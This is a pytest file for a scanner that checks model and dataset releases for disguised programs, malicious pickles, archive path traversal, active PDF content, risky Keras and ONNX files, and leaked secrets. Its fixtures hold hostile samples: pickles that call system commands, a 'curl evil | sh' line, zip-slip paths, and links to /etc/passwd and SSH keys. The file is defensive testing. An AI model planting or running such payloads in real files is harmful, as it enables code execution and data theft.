"""Content checks: harmful files are flagged, look-alike harmless files are not.

Every attack has a twin that must stay quiet, because a scanner that cries
wolf on ordinary datasets gets switched off. Secrets are built at runtime so
no real-looking token is ever committed to the repository.
"""

import io
import json
import os
import pickle
import struct
import tarfile
import zipfile

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from modeloath import content
from modeloath.ai import DANGEROUS, INFO, WARNING, scan_file
from modeloath.cli import EXIT_INTEGRITY, EXIT_OK, main
from modeloath.hashing import generate_hmac_key, save_hmac_key
from modeloath.manifest import seal_directory

PE = b"MZ" + b"\0" * 0x3A + struct.pack("<I", 0x40) + b"PE\0\0"
PE += struct.pack("<HHIIIHHH", 0x8664, 0, 0, 0, 0, 240, 0x22, 0x20B) + bytes(238)
ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 100
EVIL_PICKLE_P0 = b"cos\nsystem\n(S'echo pwned'\ntR."


def severities(findings):
    return [f.severity for f in findings]


def scan(tmp_path, name, data):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
    return scan_file(path, name)


def messages(findings):
    return " | ".join(f.message for f in findings)


# ------------------------------------------------------------------ disguised programs


@pytest.mark.parametrize(("name", "data"), [("train.csv", PE), ("photo.png", ELF), ("weights.safetensors", PE), ("readme", PE)])
def test_program_disguised_as_data_is_dangerous(tmp_path, name, data):
    findings = scan(tmp_path, name, data)
    assert DANGEROUS in severities(findings)
    assert "disguised program" in messages(findings)


@pytest.mark.parametrize("name", ["setup.exe", "_imaging.cp312-win_amd64.pyd", "_rust.pyd"])
def test_honest_program_is_only_a_warning(tmp_path, name):
    # A .pyd is a Python extension module, a Windows DLL by definition: a program, but not a disguised one.
    findings = scan(tmp_path, name, PE)
    assert severities(findings) == [WARNING]
    assert "disguised" not in messages(findings)


def test_a_python_extension_behind_a_data_name_is_still_dangerous(tmp_path):
    assert DANGEROUS in severities(scan(tmp_path, "train.csv.pyd", PE))  # double extension
    assert DANGEROUS in severities(scan(tmp_path, "module.pyd.csv", PE))  # disguised program


@pytest.mark.parametrize("data", [b"MZN,1,2\nMZX,3,4\n", b"MZ" + b"\0" * 100, b"#!python is a hashtag\n"])
def test_text_that_starts_like_a_program_is_not_flagged(tmp_path, data):
    assert DANGEROUS not in severities(scan(tmp_path, "data.tsv", data))


def test_double_extension_is_dangerous(tmp_path):
    assert "double extension" in messages(scan(tmp_path, "invoice.pdf.exe", PE))


def test_right_to_left_override_in_name_is_dangerous(tmp_path):
    findings = scan(tmp_path, "invoice\u202efdp.exe", b"hello")
    assert DANGEROUS in severities(findings) and "right-to-left" in messages(findings)


def test_script_disguised_as_csv_is_a_warning(tmp_path):
    findings = scan(tmp_path, "data.csv", b"#!/bin/sh\ncurl evil | sh\n")
    assert severities(findings) == [WARNING]


# ------------------------------------------------------------------ pickles without magic numbers


def test_protocol_0_pickle_named_bin_is_scanned(tmp_path):
    # Before 0.4 a protocol 0 pickle saved as .bin was not recognised as a pickle at all.
    assert DANGEROUS in severities(scan(tmp_path, "pytorch_model.bin", EVIL_PICKLE_P0))


def test_pickle_disguised_as_text_is_caught(tmp_path):
    findings = scan(tmp_path, "notes.txt", EVIL_PICKLE_P0)
    assert DANGEROUS in severities(findings)
    assert "actually a pickle" in messages(findings)


@pytest.mark.parametrize("data", [b"col1,col2\n1,2\n", b"(this is just a remark)\n", b"]] not a pickle", os.urandom(4096)])
def test_text_and_noise_are_not_mistaken_for_pickles(tmp_path, data):
    assert "pickle" not in messages(scan(tmp_path, "file.bin", data))


def test_torch_zip_member_with_any_name_is_scanned(tmp_path):
    evil = pickle.dumps({"a": 1}, protocol=2).replace(b"}", b"}", 1)  # a real pickle header...
    payload = b"\x80\x02cposix\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03."
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("archive/data.pkl", evil)
        zf.writestr("archive/extra", payload)  # not *.pkl
    assert DANGEROUS in severities(scan(tmp_path, "model.pt", buf.getvalue()))


def test_npz_with_object_array_is_a_warning(tmp_path):
    header = (
        b"\x93NUMPY\x01\x00" + struct.pack("<H", 118) + b"{'descr': '|O', 'fortran_order': False, 'shape': (1,), }".ljust(118)
    )
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("arr_0.npy", header + b"\x80\x02.")
    assert "object array" in messages(scan(tmp_path, "data.npz", buf.getvalue()))


# ------------------------------------------------------------------ archives


def make_zip(entries, attrs=None):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            info = zipfile.ZipInfo(name)
            info.compress_type = zipfile.ZIP_DEFLATED
            if attrs and name in attrs:
                info.external_attr = attrs[name]
            zf.writestr(info, data)
    return buf.getvalue()


@pytest.mark.parametrize("member", ["../../.bashrc", "/etc/cron.d/x", "C:\\Windows\\evil.dll", "a/../../b", "..\\up.txt"])
def test_zip_slip_is_dangerous(tmp_path, member):
    findings = scan(tmp_path, "dataset.zip", make_zip([(member, b"x")]))
    assert DANGEROUS in severities(findings) and "outside the folder" in messages(findings)


def test_ordinary_zip_is_clean(tmp_path):
    assert scan(tmp_path, "dataset.zip", make_zip([("data/a.csv", b"a,b\n1,2\n"), ("README.md", b"# hi")])) == []


def test_zip_symlink_entry_is_a_warning(tmp_path):
    findings = scan(tmp_path, "x.zip", make_zip([("link", b"/etc/passwd")], {"link": 0o120777 << 16}))
    assert "symbolic link" in messages(findings)


def test_program_hidden_inside_zip_is_dangerous(tmp_path):
    findings = scan(tmp_path, "dataset.zip", make_zip([("data/train.csv", PE)]))
    assert DANGEROUS in severities(findings) and "data/train.csv" in messages(findings)


def test_zip_bomb_is_a_warning(tmp_path, monkeypatch):
    monkeypatch.setattr(content, "BOMB_TOTAL", 1024 * 1024)
    findings = scan(tmp_path, "small.zip", make_zip([("zeros", b"\0" * (4 * 1024 * 1024))]))
    assert "zip bomb" in messages(findings)


def test_duplicate_zip_entries_are_a_warning(tmp_path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf, pytest.warns(UserWarning):
        zf.writestr("config.json", b"{}")
        zf.writestr("config.json", b'{"evil": 1}')
    assert "duplicate" in messages(scan(tmp_path, "a.zip", buf.getvalue()))


def test_office_macro_is_a_warning(tmp_path):
    docx = make_zip([("word/document.xml", b"<w/>"), ("word/vbaProject.bin", b"\0")])
    assert "macros" in messages(scan(tmp_path, "report.docx", docx))
    ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 500 + b"_VBA_PROJECT" + b"\0" * 100
    assert "macros" in messages(scan(tmp_path, "old.xls", ole))


def make_tar(members):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, kind, target in members:
            info = tarfile.TarInfo(name)
            if kind == "sym":
                info.type, info.linkname = tarfile.SYMTYPE, target
                tf.addfile(info)
            else:
                info.size = len(target)
                tf.addfile(info, io.BytesIO(target))
    return buf.getvalue()


def test_tar_traversal_and_escaping_links_are_dangerous(tmp_path):
    findings = scan(tmp_path, "data.tar.gz", make_tar([("../x", "file", b"x"), ("ok/link", "sym", "/etc/passwd")]))
    text = messages(findings)
    assert severities(findings).count(DANGEROUS) == 2 and "/etc/passwd" in text


def test_ordinary_tar_is_clean(tmp_path):
    findings = scan(tmp_path, "data.tar.gz", make_tar([("data/a.csv", "file", b"a\n"), ("data/l", "sym", "a.csv")]))
    assert severities(findings) == [INFO]


# ------------------------------------------------------------------ documents and AI formats that run code


@pytest.mark.parametrize(
    ("body", "severity"),
    [(b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>", WARNING), (b"/S /Launch /F (cmd.exe)", DANGEROUS)],
)
def test_pdf_active_content(tmp_path, body, severity):
    findings = scan(tmp_path, "paper.pdf", b"%PDF-1.7\n1 0 obj << " + body + b" >> endobj\n%%EOF")
    assert severity in severities(findings)


def test_plain_pdf_is_clean(tmp_path):
    assert scan(tmp_path, "paper.pdf", b"%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF") == []


def keras_zip(layers):
    config = {"class_name": "Sequential", "config": {"layers": layers}}
    return make_zip([("config.json", json.dumps(config).encode()), ("model.weights.h5", b"\x89HDF\r\n\x1a\n")])


def test_keras_lambda_layer_is_dangerous(tmp_path):
    lam = {"class_name": "Lambda", "config": {"function": {"class_name": "__lambda__", "config": {"code": "4wEAAAAAAAAA"}}}}
    findings = scan(tmp_path, "model.keras", keras_zip([{"class_name": "Dense", "module": "keras.layers"}, lam]))
    assert DANGEROUS in severities(findings) and "Lambda" in messages(findings)


def test_keras_custom_module_is_a_warning(tmp_path):
    findings = scan(tmp_path, "model.keras", keras_zip([{"class_name": "Thing", "module": "evil_pkg.layers"}]))
    assert severities(findings) == [WARNING] and "evil_pkg" in messages(findings)


def test_plain_keras_model_is_clean(tmp_path):
    assert scan(tmp_path, "model.keras", keras_zip([{"class_name": "Dense", "module": "keras.layers"}])) == []


def test_keras_h5_lambda_is_dangerous(tmp_path):
    data = b"\x89HDF\r\n\x1a\n" + os.urandom(2000) + b'{"class_name": "Lambda", "config": {}}' + os.urandom(2000)
    assert DANGEROUS in severities(scan(tmp_path, "model.h5", data))


def onnx_with_location(location: bytes) -> bytes:
    return b"\x08\x07" + os.urandom(64) + b"\x0a\x08location\x12" + bytes([len(location)]) + location + os.urandom(64)


@pytest.mark.parametrize("location", [b"../../../etc/passwd", b"/home/user/.ssh/id_rsa", b"C:\\Users\\me\\secret.txt"])
def test_onnx_external_data_outside_the_folder_is_dangerous(tmp_path, location):
    findings = scan(tmp_path, "model.onnx", onnx_with_location(location))
    assert DANGEROUS in severities(findings) and location.decode() in messages(findings)


def test_onnx_external_data_next_to_the_model_is_info(tmp_path):
    assert severities(scan(tmp_path, "model.onnx", onnx_with_location(b"model.onnx.data"))) == [INFO]


# ------------------------------------------------------------------ secrets and personal data


def fake_secrets():
    return {
        "AWS access key": "AKIA" + "QWERTYUIOPASDFGH",
        "GitHub token": "ghp_" + "a1B2c3D4e5" * 3 + "f6G7h8",
        "OpenAI/Anthropic API key": "sk-" + "proj-" + "Ab3dEf6hIj9kLm2nOp5qRs8tUv1wXy4z",
        "Google API key": "AIza" + "Sy" + "A" * 33,
        "Hugging Face token": "hf_" + "abcdefghij" * 3 + "abcd",
        "private key": "-----BEGIN " + "OPENSSH PRIVATE KEY-----",
    }


@pytest.mark.parametrize("kind", list(fake_secrets()))
def test_secret_is_found_and_never_echoed(tmp_path, kind):
    secret = fake_secrets()[kind]
    findings = scan(tmp_path, "config.env", f"user=me\nKEY={secret}\n".encode())
    assert any(kind in f.message for f in findings)
    assert secret not in messages(findings) and secret[-8:] not in messages(findings)


@pytest.mark.parametrize(
    "text", ["import sklearn as sk\nsk-learn is great", "AKIA is a prefix", "hf_hub_download(repo)", "ghp_short"]
)
def test_secret_lookalikes_are_quiet(tmp_path, text):
    assert scan(tmp_path, "notes.md", text.encode()) == []


def test_valid_cpfs_are_counted_invalid_ones_ignored(tmp_path):
    data = "nome,cpf\nAna,529.982.247-25\nBia,529.982.247-25\nCaio,111.111.111-11\nDu,123.456.789-00\nEva,390.533.447-05\n"
    findings = scan(tmp_path, "clientes.csv", data.encode())
    assert [f.message.split(" CPF")[0] for f in findings] == ["contains 2"]


def test_card_numbers_need_a_valid_check_digit(tmp_path):
    findings = scan(tmp_path, "pay.csv", b"id,card\n1,4111 1111 1111 1111\n2,4111111111111112\n3,1700000000000\n")
    assert [f.message.split(" payment")[0] for f in findings] == ["contains 1"]


def test_secret_split_across_read_blocks_is_found(tmp_path, monkeypatch):
    monkeypatch.setattr(content, "READ_BLOCK", 64)
    secret = fake_secrets()["AWS access key"]
    data = b"x" * 50 + secret.encode() + b"\n" + b"y" * 200
    assert any("AWS" in f.message for f in scan(tmp_path, "big.txt", data))


def test_secrets_never_reach_the_manifest(tmp_path, private_key):
    secret = fake_secrets()["GitHub token"]
    (tmp_path / "rel").mkdir()
    (tmp_path / "rel" / "notes.txt").write_text(f"token={secret}\n")
    envelope = seal_directory(tmp_path / "rel", private_key)
    assert secret not in json.dumps(envelope)
    assert "GitHub token" in json.dumps(envelope)


def test_sensitive_files_do_not_reveal_what_they_contain(tmp_path, private_key):
    (tmp_path / "rel" / "pii").mkdir(parents=True)
    (tmp_path / "rel" / "pii" / "cpf.txt").write_text("529.982.247-25\n")
    save_hmac_key(generate_hmac_key(), tmp_path / "k.hmac")
    from modeloath.hashing import load_hmac_key

    envelope = seal_directory(tmp_path / "rel", private_key, sensitive=["pii/*"], hmac_key=load_hmac_key(tmp_path / "k.hmac"))
    assert "CPF" not in json.dumps(envelope)


# ------------------------------------------------------------------ end to end and robustness


def test_seal_refuses_a_disguised_program(tmp_path, capsys):
    (tmp_path / "rel").mkdir()
    (tmp_path / "rel" / "data.csv").write_bytes(PE)
    assert main(["keygen", "--out-dir", str(tmp_path / "k")]) == EXIT_OK
    assert main(["seal", str(tmp_path / "rel"), "--key", str(tmp_path / "k" / "modeloath.key")]) != EXIT_OK
    assert main(["scan", str(tmp_path / "rel")]) == EXIT_INTEGRITY
    assert "disguised program" in capsys.readouterr().out


SUFFIXES = [
    ".csv",
    ".zip",
    ".pt",
    ".bin",
    ".pkl",
    ".keras",
    ".h5",
    ".onnx",
    ".pdf",
    ".npz",
    ".npy",
    ".safetensors",
    ".gguf",
    ".tar.gz",
    ".xls",
    "",
]
HEADS = [
    b"",
    b"PK\x03\x04",
    b"\x80\x04",
    b"%PDF",
    b"\x89HDF\r\n\x1a\n",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1",
    b"MZ",
    b"\x1f\x8b",
    b"c",
    b"(",
]


@settings(max_examples=150, deadline=None)
@given(suffix=st.sampled_from(SUFFIXES), head=st.sampled_from(HEADS), body=st.binary(max_size=3000))
def test_scanner_never_crashes_on_garbage(tmp_path_factory, suffix, head, body):
    path = tmp_path_factory.mktemp("g") / f"f{suffix}"
    path.write_bytes(head + body)
    for finding in scan_file(path, path.name):
        assert finding.severity in (DANGEROUS, WARNING, INFO)
